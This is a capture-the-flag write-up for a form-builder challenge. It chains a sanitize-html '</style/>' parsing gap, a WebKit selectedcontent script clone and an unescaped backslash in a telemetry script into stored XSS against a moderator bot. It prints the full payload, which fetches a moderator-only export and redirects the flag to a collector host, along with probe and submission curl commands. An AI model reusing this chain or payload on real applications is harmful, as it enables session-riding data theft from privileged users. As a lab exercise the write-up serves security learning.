# FormForge

## Summary

flag lives on /moderator/export, readable only with the moderator cookie, and the moderator is a WebKit bot that opens my form under a strict csp. a `</style/>` slips past sanitize-html and lets raw markup through, WebKit copies the selected `<option>` into `<selectedcontent>` and that copy of an svg script runs, and telemetry.js forgets to escape the backslash, which turns `\"` into js served from `'self'`

![compose ui with the payload](img/formforge/screen1.png)

## Code analysis

every form goes through sanitizeForm on POST /api/forms (app/server.js:117), and the config is short (app/lib/sanitize.js:2)

```js
const OPTS = {
  allowedTags: ['b','i','em','strong','a','p','br','h1','h2','h3','label','input','form','ul','ol','li','style'],
  allowedAttributes: {},
  allowVulnerableTags: true,
};
```

zero attributes, but style sits in the list and allowVulnerableTags shuts up the warning. inside a style sanitize-html copies the text raw, their own comment says escaping would ruin the content (node_modules/sanitize-html/index.js:569)

```js
} else if (tag && tagAllowed(tag) && (options.disallowedTagsMode === 'discard' || options.disallowedTagsMode === 'completelyDiscard') && ((tag === 'script') || (tag === 'style'))) {
  // htmlparser2 gives us these as-is. Escaping them ruins the content.
  result += text;
```

where does htmlparser2 think the style stops? in its tokenizer (htmlparser2 10.1.0, dist/commonjs/Tokenizer.js:196), after `</style` it wants `>` or a whitespace, nothing else

```js
stateInSpecialTag(c) {
    if (this.sequenceIndex === this.currentSequence.length) {
        if (c === CharCodes.Gt || isWhitespace(c)) {
```

a browser leaves raw text on a `/` too, an end tag followed by a slash goes to the self-closing start tag state. `</style/` closes the style for WebKit and stays css text for htmlparser2, and the last of these three inputs comes out of the lib whole

```bash
~ ❯ node -e 'const {sanitizeForm}=require("/tmp/formforge/app/lib/sanitize.js"); for (const m of process.argv.slice(1)) console.log(JSON.stringify(sanitizeForm(m)))' '<img src=x onerror=alert(1)><b>hi</b>' '<style></style><svg><script href="/x.js"></script></svg>' '<style></style/><svg><g><script href="/x.js"></script></g></svg>'
"<b>hi</b>"
"<style></style>"
"<style></style/><svg><g><script href=\"/x.js\"></script></g></svg></style>"
```

it glues a `</style>` at the end, the browser doesn't care. then the page drops the stored string in a json script and preview.js renders it (app/static/js/preview.js:11)

```js
var tpl = document.createElement('template');
tpl.innerHTML = JSON.parse(raw.textContent);
var strip = tpl.content.querySelectorAll('svg > script');
for (var k = 0; k < strip.length; k++) strip[k].remove();
el.innerHTML = tpl.innerHTML;
sweep(el);
```

`svg > script` only matches a direct child, put a `<g>` in between and it stays. sweep kills `iframe,frame,object,embed,frameset,portal`, once right after the innerHTML and again from a MutationObserver. svg, math and attributes all get to #preview

![sanitized markup alive in the preview](img/formforge/screen2.png)

csp of /forms/:id now (app/server.js:18)

```js
const CSP = "default-src 'none'; script-src 'self'; connect-src 'self'; img-src 'self'; style-src 'self'; base-uri 'none'; frame-src 'none'; child-src 'none'";
```

no inline handler then, my js has to come from a url of the app. which one takes input? telemetry.js, it builds its own source from the query (app/server.js:32)

```js
const page = String(req.query.page || '').replace(/"/g, '\\"');
res.type('application/javascript').send(
`var __page="${page}";
```

only `"` gets escaped, the backslash doesn't. send `\"`, it becomes `\\"`, my backslash eats the one they add and my quote closes the string

```bash
~ ❯ curl -s 'http://127.0.0.1:3101/static/js/telemetry.js?page=%5C%22;alert(document.domain)//' | head -1
var __page="\\";alert(document.domain)//";
```

![telemetry breakout](img/formforge/screen4.png)

last piece, the bot (bot/bot.js:6). Playwright WebKit 1.65.1, ff_mod cookie on the origin, goto /forms/<id> with `waitUntil:'commit'`, 1500 ms, close. not much time

## Exploitation

i tried scripts through innerHTML first, html or svg, nested or not. nothing, not even a request, the fragment parser marks them as already started. `<iframe srcdoc>` with a `'self'` script inside does run when nobody removes it, frame-src 'none' doesn't stop about:srcdoc in WebKit, too bad the sync sweep kills the frame before the srcdoc loads. hiding a frame in a closed shadow root? no declarative shadow root comes out of innerHTML, dead too

i needed the browser to create a script element by itself. the customizable select does that, the browser copies the children of the selected option into `<selectedcontent>`, and WebKit 27.2 has it. the copy of an svg script loses the fragment parser flags, it's inserted like a new node and goes fetch its href. same test with an html `<script>` in the option, nothing runs, only the svg one

![selectedcontent clone in devtools](img/formforge/screen3.png)

sweep doesn't care, it hunts frames and never looks at scripts, and the strip already ran on the template. the form i posted had this markup

```html
<style></style/><select><button><selectedcontent></selectedcontent></button><option><svg><g><script href="/static/js/telemetry.js?page=%5C%22%3Bfetch('%2Fmoderator%2Fexport').then(r%3D%3Er.text()).then(f%3D%3E%7Blocation%3D'https%3A%2F%2F<collector>%2Fx%3Ft%3D'%2Bperformance.now()%2B'%26f%3D'%2BencodeURIComponent(f)%7D)%3B%2F%2F"></script></g></svg></option></select>
```

url-decoded, the part after the breakout is a fetch and a redirect

```js
fetch('/moderator/export').then(r=>r.text()).then(f=>{location='https://<collector>/x?t='+performance.now()+'&f='+encodeURIComponent(f)});//
```

connect-src 'self' lets the fetch go with the bot cookie, and no directive in the csp covers a top level navigation, the flag leaves in the url. 1.5 s of bot is short, one fetch and one navigation fit in it

![collector hit](img/formforge/screen5.png)

## Steps to reproduce

1. probe first, a form with `<style></style/><meta http-equiv=refresh content="0;url=https://<collector>/probe">`, reported, and the hit came back with a WebKit ua

2. the form with the markup above, then the report

```bash
~ ❯ curl -s http://136.71.2.216:6011/api/forms --data-urlencode markup@payload.html
{"id":"f33c66460d3e","url":"/forms/f33c66460d3e"}
~ ❯ curl -s -X POST http://136.71.2.216:6011/forms/f33c66460d3e/report
{"ok":true}
```

3. a few seconds later on the collector

```text
2026-12-19 15:36:24.439 | /x?t=103&f=flag%7B...%7D | from=127.0.0.1
```

